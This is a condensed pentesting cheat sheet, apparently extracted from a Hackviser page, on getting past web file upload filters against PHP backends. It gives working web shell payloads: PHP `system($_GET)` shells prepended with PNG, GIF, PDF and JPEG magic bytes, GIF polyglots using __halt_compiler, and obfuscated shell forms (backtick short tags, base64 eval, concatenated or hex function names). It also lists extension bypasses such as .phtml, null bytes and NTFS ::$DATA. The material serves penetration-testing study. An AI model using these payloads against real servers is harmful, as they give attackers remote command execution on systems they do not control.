# Extracted: Hackviser file upload
Source: 05-hackviser-file-upload.md | https://hackviser.com/tactics/pentesting/web/file-upload

- Vuln type / sub-variant: payload arsenal - extension/magic-byte/content-filter bypass, polyglots.
- Target type: PHP backend, content scanners, magic-byte validators.
- Recon signal: extension wordlist fuzz (Burp Intruder / Fuxploider / Nuclei file/).
- Root cause: validation layers each bypassable.
- Exploitation steps: magic-byte prepend (`\x89PNG...<?php system($_GET["cmd"]);?>` for PNG, `GIF89a<?php...` GIF, `%PDF-1.5<?php...` PDF, `\xFF\xD8\xFF\xE0<?php...` JPEG, `\x50\x4B\x03\x04` ZIP); polyglot `GIF89a<?php system(...);__halt_compiler();?>`; obfuscated PHP for content scanners.
- Bypasses: case (.PHP), alt (.phtml/.pht/.phps/.phar/.pgif/.inc), double-ext, null-byte, NTFS `::$DATA`, trailing dot/space, obfuscated PHP (`<?=\`$_GET[0]\`?>`, base64 eval, string-concat `'sy'.'stem'`, hex `\x73...`, assert, create_function).
- Impact: RCE.
- Bounty: n/a (reference).
- Lesson: when content is SCANNED (not just extension/magic), obfuscate the PHP (short tags, concat, hex, base64, assert); `__halt_compiler()` lets a GIF/ZIP polyglot stay a valid image while PHP after it executes. Combine magic-byte + obfuscation + extension bypass against layered filters.
